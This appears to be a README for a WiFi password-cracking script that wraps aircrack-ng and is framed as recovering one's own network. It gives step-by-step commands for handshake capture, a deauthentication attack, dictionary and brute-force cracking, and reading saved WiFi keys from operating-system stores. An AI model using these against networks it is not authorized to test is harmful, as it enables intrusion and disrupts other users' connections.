# WiFi Password Recovery (`wifi_bruteforce.py`)

Recover a WPA/WPA2 passphrase from a captured handshake — **your own network only**.

> Authorized use only: you must own the network or have explicit written
> permission from the owner. Unauthorized access to networks is illegal in most
> jurisdictions.

---

## Reality check (read this first)

True brute-forcing of WPA2 is impractical. A random 8-character password over
`[a-z0-9]` has ~2.8 trillion combinations, and every candidate must be verified
against a captured 4-way handshake using **4096 iterations of PBKDF2-HMAC-SHA1**.

- A good GPU (hashcat) does ~1M guesses/sec.
- `aircrack-ng` on CPU does far less.
- A truly random 8-char password = **years/decades** of compute.

The only things that ever actually work are:

1. **Dictionary attacks** — trying common passwords/wordlists.
2. **Pattern guessing** — e.g. `name123`, `phone number`, `address`.
3. **Recovering the saved password** from a device or the router itself.

---

## Quick recovery (often faster than any brute force)

| Where | How |
|-------|-----|
| Router admin page | Open `http://192.168.1.1` (or `192.168.0.1`), log in, go to Wireless settings — the password is shown or resettable. |
| Windows | `netsh wlan show profile name="SSID" key=clear` |
| macOS | `security find-generic-password -ga "SSID" -w` |
| Linux (NetworkManager) | `sudo cat /etc/NetworkManager/system-connections/SSID.nmconnection` |
| Android | Saved networks are in `/data/misc/wifi/WifiConfigStore.xml` (root required). |

---

## Prerequisites

```bash
sudo apt install aircrack-ng        # Debian/Ubuntu
sudo pacman -S aircrack-ng          # Arch
```

You also need a **captured 4-way handshake** (`.cap` file) before the script can
do anything.

---

## Step 1 — Capture the handshake

```bash
# Put the card into monitor mode
sudo airmon-ng start wlan0

# Scan to find the target (note BSSID and channel)
sudo airodump-ng wlan0mon

# Capture on the target channel, writing to handshake.cap
sudo airodump-ng -c <channel> --bssid <BSSID> -w handshake wlan0mon

# In a second terminal: force a client to reconnect (deauth)
sudo aireplay-ng -0 5 -a <BSSID> wlan0mon
```

A successful capture shows `WPA handshake: <BSSID>` in the airodump-ng header.

---

## Step 2 — Run the script

### Dictionary attack (practical)

```bash
sudo python3 wifi_bruteforce.py \
    --bssid AA:BB:CC:DD:EE:FF \
    --cap handshake.cap \
    dict --wordlist rockyou.txt
```

### Brute force (short passwords only)

```bash
sudo python3 wifi_bruteforce.py \
    --bssid AA:BB:CC:DD:EE:FF \
    --cap handshake.cap \
    bruteforce --charset abcdefghijklmnopqrstuvwxyz0123456789 --min 6 --max 6
```

The script warns if you exceed ~10M candidates (anything beyond that is
unrealistic on CPU with aircrack-ng).

---

## Arguments

| Argument | Mode | Description |
|----------|------|-------------|
| `--bssid` | both | Target AP MAC, e.g. `AA:BB:CC:DD:EE:FF` |
| `--cap` | both | Path to captured handshake `.cap` file |
| `--wordlist` | dict | Path to wordlist file |
| `--charset` | bruteforce | Characters to combine, e.g. `abcdefghijklmnopqrstuvwxyz0123456789` |
| `--min` | bruteforce | Minimum password length |
| `--max` | bruteforce | Maximum password length |

---

## Example run

```
$ sudo python3 wifi_bruteforce.py --bssid AA:BB:CC:DD:EE:FF --cap handshake.cap dict --wordlist rockyou.txt
[*] Running: aircrack-ng -a 2 -b AA:BB:CC:DD:EE:FF -w rockyou.txt handshake.cap
[*] This can take a long time. Ctrl+C to stop.

                                 Aircrack-ng 1.7

      [00:00:05] 10000/96000000 keys tested (0.01%)

      Current passphrase: pineapple123

                           KEY FOUND! [ pineapple123 ]
```

---

## Legal reminder

This tool is for **recovering access to your own network** or for security
testing with explicit written authorization. Using it against a network you do
not own is illegal in most jurisdictions.
